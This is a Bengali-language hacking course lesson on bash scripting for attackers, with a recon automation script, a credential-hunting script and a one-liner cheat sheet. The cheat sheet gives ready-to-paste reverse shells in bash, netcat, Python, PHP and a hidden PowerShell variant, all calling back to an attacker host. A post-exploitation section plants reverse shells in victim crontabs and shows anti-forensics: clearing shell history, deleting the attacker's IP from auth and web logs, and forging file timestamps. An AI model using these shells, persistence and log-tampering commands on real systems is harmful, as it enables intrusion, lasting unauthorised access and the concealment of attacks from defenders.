# ক্লাস ০৭: Bash Scripting for Hackers — Automation, Recon, One-liners 🖥️

> **লেভেল:** Intermediate | **সময়:** ৩ ঘণ্টা | **পূর্বশর্ত:** ক্লাস ০১ (Linux basics)

---

## 🎯 এই ক্লাসে যা শিখব

- Bash scripting fundamentals (hacker-focused)
- Variables, loops, conditions — practical use
- Function-based recon scripts
- One-liner cheat sheet (copy-paste ready)
- Automated recon pipeline
- Reverse shell one-liners
- Log parsing ও data extraction
- Cron jobs ও persistence scripts

---

## 📚 Bash Essentials (Quick Reference)

```bash
# ══════════════════════════════════════
# VARIABLES ও INPUT
# ══════════════════════════════════════
TARGET="10.10.10.1"
PORT=80
WORDLIST="/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt"

# User input
read -p "Enter target IP: " TARGET
read -sp "Enter password: " PASSWORD  # silent input
echo ""

# Default values
TARGET=${1:-"10.10.10.1"}    # $1 না থাকলে default
PORT=${2:-80}

# String operations
echo ${TARGET}               # value
echo ${#TARGET}              # length
echo ${TARGET/10/192}        # replace
echo ${TARGET:0:7}           # substring

# ══════════════════════════════════════
# CONDITIONS
# ══════════════════════════════════════
if [[ -z "$TARGET" ]]; then   # empty check
    echo "[-] No target specified!"
    exit 1
fi

if [[ "$TARGET" =~ ^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$ ]]; then
    echo "[+] Valid IP: $TARGET"
else
    echo "[*] Resolving hostname..."
    TARGET=$(dig +short $TARGET | head -1)
fi

# File checks
if [[ -f "/etc/passwd" ]]; then echo "File exists"; fi
if [[ -d "/tmp/loot" ]]; then echo "Dir exists"; fi
if [[ -r "$WORDLIST" ]]; then echo "Readable"; fi
if [[ -x "/usr/bin/nmap" ]]; then echo "Executable"; fi

# ══════════════════════════════════════
# LOOPS
# ══════════════════════════════════════
# IP range loop
for i in {1..254}; do
    ping -c1 -W1 192.168.1.$i &>/dev/null && echo "192.168.1.$i is UP"
done

# File loop
while IFS= read -r line; do
    echo "Checking: $line"
done < wordlist.txt

# Parallel loop (fast!)
while IFS= read -r host; do
    nmap -sn $host &   # & = background
done < hosts.txt
wait                   # সব complete হওয়া পর্যন্ত অপেক্ষা

# Port loop
for port in 21 22 23 25 80 443 445 3306 3389; do
    timeout 1 bash -c "echo >/dev/tcp/$TARGET/$port" 2>/dev/null && \
        echo "[+] Port $port OPEN"
done

# Array loop
declare -a TOOLS=("nmap" "gobuster" "sqlmap" "nikto" "hydra")
for tool in "${TOOLS[@]}"; do
    if command -v $tool &>/dev/null; then
        echo "[+] $tool installed"
    else
        echo "[-] $tool NOT FOUND — install: sudo apt install $tool"
    fi
done

# ══════════════════════════════════════
# FUNCTIONS
# ══════════════════════════════════════
banner() {
    echo "════════════════════════════════"
    echo "  $1"
    echo "════════════════════════════════"
}

check_root() {
    if [[ $EUID -ne 0 ]]; then
        echo "[-] Run as root: sudo $0 $@"
        exit 1
    fi
}

log() {
    local level=$1
    local msg=$2
    local timestamp=$(date '+%H:%M:%S')
    case $level in
        INFO)  echo -e "\e[34m[$timestamp][*]\e[0m $msg" ;;
        GOOD)  echo -e "\e[32m[$timestamp][+]\e[0m $msg" ;;
        BAD)   echo -e "\e[31m[$timestamp][-]\e[0m $msg" ;;
        WARN)  echo -e "\e[33m[$timestamp][!]\e[0m $msg" ;;
    esac
}

log INFO "Starting recon..."
log GOOD "Port 80 is open"
log BAD "Port 22 closed"
```

---

## 🔍 Complete Recon Script

```bash
#!/bin/bash
# ultimate_recon.sh — Automated reconnaissance

set -euo pipefail  # strict mode

# ══════════════════════════════════════
# CONFIG
# ══════════════════════════════════════
TARGET="${1:?Usage: $0 <target> [output_dir]}"
OUTDIR="${2:-./recon_$(date +%Y%m%d_%H%M%S)}"
THREADS=100
WORDLIST_DIR="/usr/share/seclists"

# Create output structure
mkdir -p "$OUTDIR"/{nmap,web,dns,screenshots}

# Logging
LOG="$OUTDIR/recon.log"
exec > >(tee -a "$LOG") 2>&1

# ══════════════════════════════════════
# UTILITY FUNCTIONS
# ══════════════════════════════════════
log() { echo -e "\e[32m[$(date +%H:%M:%S)][+]\e[0m $*"; }
warn() { echo -e "\e[33m[$(date +%H:%M:%S)][!]\e[0m $*"; }
info() { echo -e "\e[34m[$(date +%H:%M:%S)][*]\e[0m $*"; }

check_tool() {
    command -v "$1" &>/dev/null || { warn "$1 not found! Install: sudo apt install $1"; return 1; }
}

# ══════════════════════════════════════
# PHASE 1: HOST DISCOVERY
# ══════════════════════════════════════
phase1_discovery() {
    info "Phase 1: Host Discovery"

    # Ping check
    if ping -c1 -W2 "$TARGET" &>/dev/null; then
        log "Host is UP (ping)"
    else
        warn "Ping failed — may be blocked. Continuing..."
    fi

    # DNS resolution
    if [[ ! "$TARGET" =~ ^[0-9.]+$ ]]; then
        IP=$(dig +short "$TARGET" | head -1)
        log "Resolved to: $IP"
        echo "$IP" > "$OUTDIR/ip.txt"
    else
        echo "$TARGET" > "$OUTDIR/ip.txt"
    fi
}

# ══════════════════════════════════════
# PHASE 2: PORT SCANNING
# ══════════════════════════════════════
phase2_portscan() {
    info "Phase 2: Port Scanning"
    local ip=$(cat "$OUTDIR/ip.txt")

    # Fast scan all ports
    if check_tool rustscan; then
        info "Fast scan with rustscan..."
        rustscan -a "$ip" --ulimit 5000 -- \
            -sV -sC -oA "$OUTDIR/nmap/full" 2>/dev/null
    else
        info "Using nmap (slower)..."
        nmap -p- --min-rate 5000 -oA "$OUTDIR/nmap/allports" "$ip"
        PORTS=$(grep "open" "$OUTDIR/nmap/allports.gnmap" | \
            grep -oP '\d+(?=/open)' | paste -sd,)
        nmap -p"$PORTS" -sV -sC -oA "$OUTDIR/nmap/detailed" "$ip"
    fi

    # Extract open ports
    grep "open" "$OUTDIR/nmap/full.nmap" 2>/dev/null || \
    grep "open" "$OUTDIR/nmap/detailed.nmap" | tee "$OUTDIR/open_ports.txt"
    log "Port scan complete! Results: $OUTDIR/nmap/"
}

# ══════════════════════════════════════
# PHASE 3: WEB ENUMERATION
# ══════════════════════════════════════
phase3_web() {
    info "Phase 3: Web Enumeration"

    for port in 80 443 8080 8443 8000 8888; do
        # Check if port is open
        if grep -q "$port/tcp.*open" "$OUTDIR/open_ports.txt" 2>/dev/null; then
            proto=$([ "$port" = "443" ] || [ "$port" = "8443" ] && echo "https" || echo "http")
            url="${proto}://${TARGET}:${port}"

            info "Enumerating $url"

            # Directory fuzzing
            if check_tool ffuf; then
                ffuf -u "$url/FUZZ" \
                    -w "$WORDLIST_DIR/Discovery/Web-Content/raft-medium-directories.txt" \
                    -mc 200,201,204,301,302,307,401,403 \
                    -t $THREADS \
                    -o "$OUTDIR/web/ffuf_${port}.json" \
                    -s 2>/dev/null
            fi

            # Nikto scan
            if check_tool nikto; then
                nikto -h "$url" -output "$OUTDIR/web/nikto_${port}.txt" 2>/dev/null &
            fi

            # Tech fingerprint
            if check_tool whatweb; then
                whatweb -a 3 "$url" | tee "$OUTDIR/web/tech_${port}.txt"
            fi
        fi
    done

    wait
    log "Web enumeration complete!"
}

# ══════════════════════════════════════
# PHASE 4: DNS ও SUBDOMAIN
# ══════════════════════════════════════
phase4_dns() {
    info "Phase 4: DNS Enumeration"

    # DNS records
    for type in A AAAA MX NS TXT SOA; do
        dig "$type" "$TARGET" +short >> "$OUTDIR/dns/dns_records.txt"
    done

    # Zone transfer attempt
    nmap --script=dns-zone-transfer -p53 "$TARGET" > "$OUTDIR/dns/zone_transfer.txt"

    # Subdomain enumeration
    if check_tool subfinder; then
        subfinder -d "$TARGET" -o "$OUTDIR/dns/subdomains.txt" -silent
        log "Found $(wc -l < "$OUTDIR/dns/subdomains.txt") subdomains"
    fi

    # Check alive
    if check_tool httpx; then
        cat "$OUTDIR/dns/subdomains.txt" | \
            httpx -silent -status-code -title -tech-detect \
            -o "$OUTDIR/dns/alive_subdomains.txt"
    fi
}

# ══════════════════════════════════════
# MAIN
# ══════════════════════════════════════
main() {
    echo "╔══════════════════════════════════╗"
    echo "║   Ultimate Recon — v5            ║"
    echo "╚══════════════════════════════════╝"
    info "Target: $TARGET"
    info "Output: $OUTDIR"

    phase1_discovery
    phase2_portscan
    phase3_web
    phase4_dns

    log "═══ RECON COMPLETE ═══"
    info "Results saved to: $OUTDIR"
    find "$OUTDIR" -name "*.txt" -o -name "*.nmap" | \
        xargs wc -l 2>/dev/null | sort -rn | head -10
}

main

# Usage:
# chmod +x ultimate_recon.sh
# ./ultimate_recon.sh example.com ./output
```

---

## ⚡ One-Liner Cheat Sheet

```bash
# ══════════════════════════════════════
# NETWORK DISCOVERY
# ══════════════════════════════════════
# Ping sweep (fast)
for i in {1..254}; do ping -c1 -W1 192.168.1.$i &>/dev/null && echo "UP: 192.168.1.$i" & done; wait

# Port check without tools
for p in 21 22 80 443 445 3306 3389; do timeout 1 bash -c "echo >/dev/tcp/TARGET/$p" 2>/dev/null && echo "OPEN: $p"; done

# ARP scan (local network)
arp-scan --localnet | grep -v "^[^0-9]"

# ══════════════════════════════════════
# WEB RECON
# ══════════════════════════════════════
# Get all links from page
curl -s https://target.com | grep -oP 'href="[^"]*"' | cut -d'"' -f2

# Extract emails
curl -s https://target.com | grep -oE '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}'

# Subdomains from certificate transparency
curl -s "https://crt.sh/?q=%.target.com&output=json" | jq -r '.[].name_value' | sort -u

# Google dorking (simulate)
curl -s "https://www.google.com/search?q=site:target.com+filetype:pdf" | \
    grep -oP 'https?://[^"&]+\.pdf' | sort -u

# ══════════════════════════════════════
# FILE ও LOG PARSING
# ══════════════════════════════════════
# Extract IPs from file
grep -oE '([0-9]{1,3}\.){3}[0-9]{1,3}' file.txt | sort -u

# Extract URLs from file
grep -oP 'https?://[^\s"'"'"'>]+' file.txt | sort -u

# Extract credentials from log
grep -iE '(password|passwd|pwd|secret|api_key).*[=:]' access.log

# Base64 strings in file
grep -oP '[A-Za-z0-9+/]{20,}={0,2}' file.txt | while read b; do
    decoded=$(echo "$b" | base64 -d 2>/dev/null)
    [[ -n "$decoded" ]] && echo "$b → $decoded"
done

# ══════════════════════════════════════
# REVERSE SHELLS (one-liners)
# ══════════════════════════════════════
LHOST="10.10.14.1"
LPORT="4444"

# Bash reverse shell
bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1

# Netcat
nc -e /bin/bash $LHOST $LPORT
# nc without -e:
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc $LHOST $LPORT > /tmp/f

# Python3 reverse shell
python3 -c "import socket,subprocess,os;s=socket.socket();s.connect(('$LHOST',$LPORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(['/bin/sh','-i'])"

# PHP reverse shell
php -r "\$s=fsockopen('$LHOST',$LPORT);\$p=proc_open('/bin/sh -i',array(0=>array('pipe','r'),1=>array('pipe','w'),2=>array('pipe','w')),\$pi);stream_copy_to_stream(\$pi[1],\$s);stream_copy_to_stream(\$s,\$pi[0]);"

# PowerShell reverse shell (Windows)
powershell -NoP -NonI -W Hidden -Exec Bypass -Command "
\$client = New-Object System.Net.Sockets.TCPClient('$LHOST',$LPORT);
\$stream = \$client.GetStream();
[byte[]]\$bytes = 0..65535|%{0};
while((\$i = \$stream.Read(\$bytes, 0, \$bytes.Length)) -ne 0){
    \$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString(\$bytes,0,\$i);
    \$sb = (iex \$data 2>&1 | Out-String);
    \$sb2 = \$sb + 'PS ' + (pwd).Path + '> ';
    \$sbytes = ([text.encoding]::ASCII).GetBytes(\$sb2);
    \$stream.Write(\$sbytes,0,\$sbytes.Length);
    \$stream.Flush()};
\$client.Close()"

# ══════════════════════════════════════
# STABILIZE SHELL (after getting shell!)
# ══════════════════════════════════════
# Step 1: Python PTY
python3 -c "import pty; pty.spawn('/bin/bash')"
# Step 2: Background ও stty
Ctrl+Z
stty raw -echo; fg
# Step 3: Export terminal
export TERM=xterm
stty rows 40 cols 150
```

---

## 🔐 Credential Hunting Script

```bash
#!/bin/bash
# cred_hunt.sh — Find credentials in files

TARGET_DIR="${1:-.}"
OUTPUT="credentials_found.txt"

echo "[*] Hunting credentials in: $TARGET_DIR"
echo "" > "$OUTPUT"

# Patterns to search
declare -A PATTERNS
PATTERNS["password"]='[Pp]ass(word)?[_ :=]+[^\s]{3,}'
PATTERNS["api_key"]='[Aa][Pp][Ii][_-]?[Kk]ey[_ :=]+[A-Za-z0-9]{20,}'
PATTERNS["aws"]='AKIA[0-9A-Z]{16}'
PATTERNS["private_key"]='-----BEGIN .* PRIVATE KEY-----'
PATTERNS["db_password"]='[Dd][Bb][_-]?[Pp]ass(word)?[_ :=]+'
PATTERNS["jwt"]='eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+'

for name in "${!PATTERNS[@]}"; do
    echo "=== $name ===" >> "$OUTPUT"
    grep -rn -E "${PATTERNS[$name]}" \
        --include="*.php" --include="*.py" --include="*.js" \
        --include="*.env" --include="*.conf" --include="*.config" \
        --include="*.xml" --include="*.yml" --include="*.yaml" \
        "$TARGET_DIR" 2>/dev/null | head -20 >> "$OUTPUT"
done

# Config files
echo "=== CONFIG FILES ===" >> "$OUTPUT"
find "$TARGET_DIR" -name "*.env" -o -name ".env*" \
    -o -name "config.php" -o -name "wp-config.php" \
    -o -name "database.yml" \
    2>/dev/null | tee -a "$OUTPUT"

echo "[+] Results saved to $OUTPUT"
grep -c "" "$OUTPUT" > /dev/null && echo "[*] $(wc -l < $OUTPUT) lines found"
```

---

## ⏰ Cron Persistence (Post-Exploitation)

```bash
# ══════════════════════════════════════
# Linux Persistence via Cron
# ══════════════════════════════════════

# Add reverse shell to crontab
LHOST="10.10.14.1"
LPORT="4444"

# Victim-এ:
# Method 1: Current user crontab
(crontab -l 2>/dev/null; echo "*/5 * * * * bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1") | crontab -

# Method 2: System-wide (root)
echo "*/5 * * * * root bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1" >> /etc/cron.d/update

# Method 3: cron.d with script
cat > /etc/cron.d/sysupdate << 'EOF'
*/10 * * * * root /tmp/.update.sh
EOF
chmod +x /etc/cron.d/sysupdate

# ══════════════════════════════════════
# Cleanup ও Anti-Forensics
# ══════════════════════════════════════
# History clear
history -c && history -w
unset HISTFILE
export HISTFILESIZE=0

# Log tampering
sed -i '/YOUR_IP/d' /var/log/auth.log
sed -i '/YOUR_IP/d' /var/log/apache2/access.log

# Timestamp modification
touch -r /etc/passwd modified_file  # বৈধ file-এর timestamp copy
```

---

## 🎩 Pro Tips

```bash
# Tip 1: Parallel execution control
SEM=20    # max parallel jobs
for target in $(cat targets.txt); do
    while [[ $(jobs -r | wc -l) -ge $SEM ]]; do sleep 0.1; done
    scan_target "$target" &
done
wait

# Tip 2: Progress tracking
total=$(wc -l < wordlist.txt)
current=0
while IFS= read -r word; do
    ((current++))
    printf "\r[%d/%d] Testing: %-30s" $current $total "$word"
    # do work...
done < wordlist.txt
echo ""

# Tip 3: Error handling
trap 'echo "Error on line $LINENO"; exit 1' ERR
trap 'cleanup; exit 0' INT TERM

cleanup() {
    echo "\n[*] Cleaning up..."
    kill $(jobs -p) 2>/dev/null
}

# Tip 4: Colored output function
c() {
    local color=$1; shift
    case $color in
        red)    echo -e "\e[31m$@\e[0m" ;;
        green)  echo -e "\e[32m$@\e[0m" ;;
        yellow) echo -e "\e[33m$@\e[0m" ;;
        blue)   echo -e "\e[34m$@\e[0m" ;;
    esac
}
c green "[+] Success!"
c red   "[-] Failed!"
```

---

## ✅ চেকলিস্ট

- [ ] Bash variables, loops, functions ব্যবহার করতে পারি
- [ ] ultimate_recon.sh script রান করেছি কোনো target-এ
- [ ] One-liner reverse shell সব ধরনের জানি
- [ ] Shell stabilize করতে পারি (python PTY + stty)
- [ ] Credential hunting script বানিয়েছি
- [ ] Cron persistence script বুঝেছি
- [ ] নিজে একটি automated recon script লিখেছি
